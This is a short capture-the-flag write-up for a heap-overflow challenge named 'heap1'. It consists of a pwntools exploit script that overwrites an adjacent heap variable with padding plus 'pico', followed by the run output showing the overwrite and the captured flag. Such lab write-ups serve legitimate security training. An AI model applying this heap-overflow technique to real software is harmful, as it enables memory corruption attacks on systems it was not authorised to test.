### Exploit

```exploit.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './chall')




def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

# -- Exploit goes here --

# io = start()

io = remote('chatelaine.cylabacademy.net', 15430)

payload1 = b'2'
io.sendline(payload1)

payload2 = b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaapico'
io.sendline(payload2)

payload3 = b'1'
io.sendline(payload3)

payload4 = b'4'
io.sendline(payload4)

io.interactive()
```

```bash
khanh@LAPTOP-4AOS3DM5:~/CTF/picoCTF/heap1$ python exploit.py
[*] '/home/khanh/CTF/picoCTF/heap1/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
    Debuginfo:  Yes
[+] Opening connection to chatelaine.cylabacademy.net on port 15430: Done
[*] Switching to interactive mode

Welcome to heap1!
I put my data on the heap so it should be safe from any tampering.
Since my data isn't on the stack I'll even let you write whatever info you want to the heap, I already took care of using malloc for you.

Heap State:
+-------------+----------------+
[*] Address   ->   Heap Data
+-------------+----------------+
[*]   0x5958a979a2b0  ->   pico
+-------------+----------------+
[*]   0x5958a979a2d0  ->   bico
+-------------+----------------+

1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit

Enter your choice: Data for buffer:
1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit

Enter your choice: Heap State:
+-------------+----------------+
[*] Address   ->   Heap Data
+-------------+----------------+
[*]   0x5958a979a2b0  ->   aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaapico
+-------------+----------------+
[*]   0x5958a979a2d0  ->   pico
+-------------+----------------+

1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit

Enter your choice:
YOU WIN
academy{starting_to_get_the_hang_684e40ef}
[*] Got EOF while reading in interactive
$
```
